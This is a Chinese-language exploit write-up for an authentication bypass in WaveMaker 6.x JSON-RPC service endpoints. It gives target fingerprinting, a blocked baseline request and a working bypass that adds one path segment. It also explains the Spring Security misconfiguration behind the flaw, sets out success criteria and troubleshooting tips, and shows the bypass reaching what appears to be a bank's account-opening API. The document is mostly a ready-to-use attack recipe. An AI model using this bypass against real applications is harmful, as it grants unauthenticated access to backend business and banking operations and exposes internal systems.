# WaveMaker 6.x JSON-RPC 服务入口：路径段数鉴权绕过

## 前置条件
- 目标为 WaveMaker 应用（6.7.0.RELEASE 实测；判定：`/<app>/services/<svc>.json`、`/<app>/services/<svc>.smd` 存在，favicon/静态目录含 `wavemaker`、`studio` 字样，页面引用 `/studio/`、`/wavemaker/`）。
- 能访问应用端口（内网直连，或公网反代到同一应用）。
- 无需任何凭据 / Cookie / Token。

## 请求

### 基线（被拦）
```
POST /bmvadmin/services/bmvapis.json HTTP/1.1
Host: <APP_HOST>:8090
Content-Type: application/json

{"method":"altaCajaAhorro","id":"1","params":["{}"]}
```
响应：
```
HTTP/1.1 302 Found
Location: http://<APP_HOST>:8090/bmvadmin/login.html
```

### 绕过（成功）
```
POST /bmvadmin/services/zz/bmvapis.json HTTP/1.1
Host: <APP_HOST>:8090
Content-Type: application/json

{"method":"altaCajaAhorro","id":"1","params":["{}"]}
```
响应：
```
HTTP/1.1 200 OK
Content-Type: application/json

{"error":"Exception: java.io.IOException: Server returned HTTP response code: 500 for URL: http://<CORE_BANK_HOST>:8090/MasVentasApis/restservices/AltaCajaAhorro"}
```

要点：**body 一个字都不改**，只把路径从 2 段改成 3 段（`/services/zz/<svc>.json`）。这里的 500 是下游内网接口返回的，恰好证明请求已经穿透到后端业务链，不是无副作用的形式访问。

## 根因（源码/配置级）

1. `WEB-INF/project-security.xml`：
```xml
<intercept-url pattern="/securityservice.json" access="permitAll"/>
<intercept-url pattern="/*.json"      access="isAuthenticated()"/>
<intercept-url pattern="/*/*.json"    access="isAuthenticated()"/>
```
规则只覆盖 1 段与 2 段 `.json` 路径；3 段路径无任何规则匹配，Spring Security 默认放行。

2. `com.wavemaker.runtime.server.ServerUtils#getServiceName()`：取 `requestURI` 最后一个 `/` 之后的段、去掉 `.json` 扩展名——前面插入的多余段被直接忽略。

3. `web.xml` 中 `JSONRPCController` 的 `<servlet-mapping>` 为 `*.json`，即任意深度只要以 `.json` 结尾都会进控制器。

结果：`/services/zz/bmvapis.json` → 鉴权放行 → 控制器识别服务名 `bmvapis` → 执行 `altaCajaAhorro`。

## 判据
- 基线必须 HTTP 302 且 Location 指向 login 页（证明服务存在且被保护）。
- 变更后 200 + JSON 即成立；返回 `{"error":"... Server returned HTTP response code: 500 for URL: http://..."}` 也算成立（业务已执行）。
- 不要把 404 当失败绕过：404 说明服务名/上下文错了。

## 常见失败原因
| 现象 | 含义 |
|---|---|
| 404 | 应用上下文或服务名错；servlet-mapping 非 `*.json` |
| 多段后 400 / 403 | 目标已改为 `/services/**` 或 filter 按 servletPath 校验（已修补） |
| 多段后落到登录页静态资源 | 反代先把多余段归一化 → curl 加 `--path-as-is` |
| 必须带 Cookie 才有响应 | 另有 filter/网关校验，本条不适用 |

## 影响面写法
该入口是后台页面（如审批/开户页）调用后端服务的唯一通道，绕过即等价于「免登录拿到后台业务 API 的调用能力」；若被调方法内部再固定地址转发到内网系统，则相当于把内网 API 暴露成公开代理（本例核心银行 REST 的 500 原文可被打出）。